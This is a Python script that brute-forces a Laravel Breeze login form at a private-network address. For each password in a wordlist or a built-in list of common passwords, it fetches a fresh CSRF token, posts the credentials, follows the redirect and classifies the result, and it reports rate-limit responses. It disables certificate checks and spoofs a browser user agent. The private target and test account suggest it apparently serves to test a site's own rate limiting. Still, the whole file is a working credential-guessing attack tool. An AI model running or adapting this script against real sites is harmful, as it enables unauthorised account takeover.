#!/usr/bin/env python3
"""
Brute-force the Laravel login form at https://192.168.1.24:8443/login
the way a real attacker would — single continuous session, fresh CSRF
token before each POST, detection via final redirect destination.

Usage:
    python3 brute_force_login.py [wordlist.txt]

    If no wordlist is given, a built-in list of ~10 common passwords is used.
"""

import sys
import re
import warnings

import requests

# ---------------------------------------------------------------------------
# Why disable SSL verification?
#   The server uses a self-signed TLS certificate (mkcert).  By default,
#   requests would reject it.  A real attacker targeting a production site
#   would not care about certificate validity — they just want the endpoint.
#   We suppress the InsecureRequestWarning so the output stays clean.
# ---------------------------------------------------------------------------
warnings.filterwarnings("ignore", message="Unverified HTTPS request")

TARGET = "https://192.168.1.24:8443/login"
LOGIN_PATH = "/login"        # failure redirect lands here
DASHBOARD_PATH = "/dashboard"  # success redirect lands here (Laravel Breeze default)

DEFAULT_PASSWORDS = [
    "password",
    "123456",
    "12345678",
    "qwerty",
    "letmein",
    "admin",
    "welcome",
    "monkey",
    "sunshine",
    "password1",
]


def load_wordlist(path: str | None) -> list[str]:
    """Load passwords from a file (one per line), or return the defaults."""
    if path is None:
        return list(DEFAULT_PASSWORDS)
    with open(path, encoding="utf-8", errors="replace") as fh:
        return [line.strip() for line in fh if line.strip()]


def extract_csrf_token(html: str) -> str | None:
    """
    Pull the CSRF token from the hidden _token <input>.

    Laravel's Blade renders:
        <input type="hidden" name="_token" value="...">

    We use a regex instead of BeautifulSoup to keep dependencies minimal.
    """
    m = re.search(
        r'<input[^>]*name=["\']_token["\'][^>]*value=["\']([^"\']+)["\']',
        html,
    )
    return m.group(1) if m else None


def classify_failure(html: str) -> str:
    """
    Inspect the login page body to determine *why* login failed.

    Called only after we've confirmed the user is still on /login
    (i.e. authentication did NOT succeed).
    """
    if "Too many login attempts" in html:
        # Extract the wait time if present
        m = re.search(r"(\d+)\s*seconds?", html)
        suffix = f" ({m.group(1)}s wait)" if m else ""
        return f"RATE LIMITED{suffix}"
    if "credentials do not match" in html.lower():
        return "FAILED (wrong credentials)"
    # Catch-all — should not happen in normal operation with the default
    # Breeze templates, but guards against unexpected page changes.
    return "FAILED (unknown reason — on /login but no recognizable error text)"


def attempt_login(
    session: requests.Session,
    email: str,
    password: str,
) -> tuple[str, bool]:
    """
    Single login attempt: GET fresh token, POST credentials, follow
    redirect, classify result.

    Returns (outcome_label, is_success).
    """
    # --- Step 1: GET the login page to obtain a fresh CSRF token ---
    # Why a fresh GET every time?  Laravel's CSRF token is bound to the
    # session.  While we keep the *session* alive across attempts (so the
    # rate limiter sees us as one continuous client), Laravel rotates or
    # one-time-uses CSRF tokens.  If we POST with a token we already used,
    # the server returns 419 TokenMismatchException.
    #
    # Using requests.Session() ensures the session cookie set by the GET
    # response is automatically attached to the subsequent POST — no
    # manual cookie-jar management needed.
    try:
        get_resp = session.get(TARGET, timeout=10, verify=False)
    except requests.RequestException as exc:
        return f"NETWORK ERROR (GET) — {exc}", False

    csrf = extract_csrf_token(get_resp.text)
    if csrf is None:
        return "COULD NOT EXTRACT CSRF TOKEN", False

    # --- Step 2: POST credentials + CSRF token, follow any redirect ---
    # Why allow_redirects=True?
    #   Laravel returns HTTP 302 for BOTH success and failure:
    #     - Success → redirects to /dashboard
    #     - Failure → redirects back to /login  (with errors in session flash)
    #   A 302 alone tells us nothing.  We follow the redirect and inspect
    #   the FINAL URL.  That's the real signal:
    #     - /login    = authentication rejected
    #     - /dashboard = authentication accepted
    #
    # Why keep the same session across ALL attempts?
    #   The rate limiter in LoginRequest is keyed by email + IP, NOT by
    #   session token.  Creating a new session per attempt would not reset
    #   the rate-limit counter, but it would be unrealistic — a real
    #   attacker uses one browser session the whole time.  More importantly,
    #   the HTTP 302-on-failure behaviour means Laravel preserves the
    #   session flash data (error messages) across the redirect.  If we
    #   didn't follow the redirect, we'd never see the error text.
    #
    #   With allow_redirects=True, requests follows the 302 automatically,
    #   the session cookie is preserved, and the final response contains
    #   either the /login page (with inline errors) or the /dashboard page.
    post_data = {
        "_token": csrf,
        "email": email,
        "password": password,
    }
    try:
        post_resp = session.post(
            TARGET,
            data=post_data,
            allow_redirects=True,
            timeout=10,
            verify=False,
        )
    except requests.RequestException as exc:
        return f"NETWORK ERROR (POST) — {exc}", False

    # --- Step 3: Classify based on where we ended up ---
    final_url = post_resp.url

    if DASHBOARD_PATH in final_url:
        return "SUCCESS (redirected to dashboard)", True

    if LOGIN_PATH in final_url:
        return classify_failure(post_resp.text), False

    # Shouldn't happen with Breeze, but be safe.
    return f"UNKNOWN DESTINATION: {final_url}", False


def main() -> None:
    wordlist_path = sys.argv[1] if len(sys.argv) > 1 else None
    passwords = load_wordlist(wordlist_path)

    # Single requests.Session for all attempts — real browser behaviour.
    # The session cookie from the first GET persists, and the rate limiter
    # correctly counts attempts against the same email+IP regardless.
    session = requests.Session()
    session.headers.update({
        "User-Agent": (
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        ),
    })

    print(f"[*] Loaded {len(passwords)} passwords")
    print(f"[*] Target: {TARGET}")
    print(f"[*] Email:  test@example.com")
    print(f"[*] Session: single session across all attempts")
    print()

    for idx, pwd in enumerate(passwords, start=1):
        outcome, is_success = attempt_login(session, "test@example.com", pwd)
        print(f"[{idx:3d}] password={pwd:30s} → {outcome}")

        if is_success:
            print("\n[!] SUCCESS — password found.  Stopping.")
            return

    print("\n[*] Wordlist exhausted — no valid password found.")


if __name__ == "__main__":
    main()
